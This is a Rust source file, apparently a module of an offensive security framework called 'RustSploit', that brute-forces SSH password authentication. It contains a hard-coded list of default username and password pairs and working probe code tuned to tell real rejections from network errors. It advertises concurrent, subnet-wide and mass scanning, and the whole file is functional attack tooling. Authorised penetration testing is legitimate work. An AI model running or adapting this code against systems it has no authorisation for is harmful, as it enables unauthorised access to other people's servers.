//! SSH password brute-force — protocol probe only.
//!
//! All harness concerns (wordlist prompting/loading, combo generation,
//! streaming for large lists, concurrency, retries, throttling, loot and
//! findings) live in `crate::utils::creds_helper` + the bruteforce engine;
//! the scheduler fans a CIDR/file/random target out to one single-host
//! invocation of this module per host.

use anyhow::{Context, Result, anyhow};
use ssh2::Session;
use std::net::ToSocketAddrs;
use std::time::Duration;
use tokio::{task::spawn_blocking, time::timeout};

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_SSH_PORT: u16 = 22;

const DEFAULT_CREDENTIALS: &[(&str, &str)] = &[
    ("root", "root"),
    ("admin", "admin"),
    ("user", "user"),
    ("guest", "guest"),
    ("root", "123456"),
    ("admin", "123456"),
    ("root", "password"),
    ("admin", "password"),
    ("root", ""),
    ("admin", ""),
    ("ubuntu", "ubuntu"),
    ("test", "test"),
    ("oracle", "oracle"),
];

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "SSH Brute Force".to_string(),
        description: "Brute-force SSH authentication using username/password wordlists. Supports default credential testing, combo mode, concurrent connections, and subnet/mass scanning.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(22),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "ssh",
            default_port: DEFAULT_SSH_PORT,
            source_module: "creds/generic/ssh_bruteforce",
            defaults: DEFAULT_CREDENTIALS,
            password_only: false,
            skip_precheck: false,
        },
        |host, port, user, pass, timeout| async move {
            let addr = crate::utils::network::format_host_port(&host, port);
            probe(&addr, &user, &pass, timeout).await
        },
    )
    .await
}

async fn probe(addr: &str, user: &str, pass: &str, timeout_duration: Duration) -> LoginResult {
    match try_ssh_login(addr, user, pass, timeout_duration).await {
        Ok(true) => LoginResult::Success,
        Ok(false) => LoginResult::AuthFailed,
        Err(e) => LoginResult::Error {
            message: format!("{e:#}"),
            retryable: true,
        },
    }
}

async fn try_ssh_login(
    normalized_addr: &str,
    user: &str,
    pass: &str,
    timeout_duration: Duration,
) -> Result<bool> {
    let user_owned = user.to_string();
    let pass_owned = pass.to_string();
    let addr_owned = normalized_addr.to_string();

    let handle = spawn_blocking(move || {
        let socket_addr: std::net::SocketAddr = addr_owned
            .parse()
            .or_else(|e| {
                tracing::debug!("SSH addr parse failed ({e:#}), falling back to DNS");
                addr_owned.to_socket_addrs().and_then(|mut a| {
                    a.next().ok_or_else(|| {
                        std::io::Error::new(std::io::ErrorKind::NotFound, "No addresses resolved")
                    })
                })
            })
            .with_context(|| format!("Cannot resolve address {}", addr_owned))?;
        let tcp = crate::utils::blocking_tcp_connect(&socket_addr, timeout_duration)
            .context("Connection error")?;
        tcp.set_read_timeout(Some(timeout_duration))?;
        tcp.set_write_timeout(Some(timeout_duration))?;

        let mut sess = Session::new().context("Failed to create SSH session")?;
        // `as_millis` is u128; clamp instead of truncating with `as u32`
        // (a >49-day timeout would wrap libssh2's millisecond deadline).
        sess.set_timeout(u32::try_from(timeout_duration.as_millis()).unwrap_or(u32::MAX));
        sess.set_tcp_stream(tcp);

        sess.handshake().context("SSH handshake failed")?;

        // A rejected password is a *definitive* failed login, not a
        // retryable transport error. ssh2 returns Err when authentication
        // is refused, so propagating it with `?` (as before) made every
        // wrong password look like a connection error: it triggered
        // retries/backoff, inflated the error stats, and falsely tripped
        // lockout detection.
        let authed = match sess.userauth_password(&user_owned, &pass_owned) {
            Ok(_) => sess.authenticated(),
            Err(e) => {
                // Only a genuine auth REJECTION is a definitive Ok(false).
                // Transport/method errors (socket recv/send, timeout, KEX,
                // "method not supported") must propagate so the engine retries
                // instead of recording a possibly-valid password as "wrong".
                if creds_helper::is_ssh_auth_rejection(&e) {
                    tracing::trace!("SSH auth rejected: {e}");
                    false
                } else {
                    if let Err(d) = sess.disconnect(None, "", None) {
                        tracing::trace!("SSH disconnect: {d}");
                    }
                    return Err(anyhow!("SSH auth transport error: {e}"));
                }
            }
        };

        if let Err(e) = sess.disconnect(None, "", None) {
            tracing::trace!("SSH disconnect: {e}");
        }
        Ok(authed)
    });

    let join_result = timeout(timeout_duration + Duration::from_secs(2), handle)
        .await
        .map_err(|e| anyhow!("Connection timeout: {e}"))?;

    join_result.context("Join error")?
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn ssh_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/ssh_bruteforce",
    native,
    pre_check = ssh_bruteforce_pre_check
);
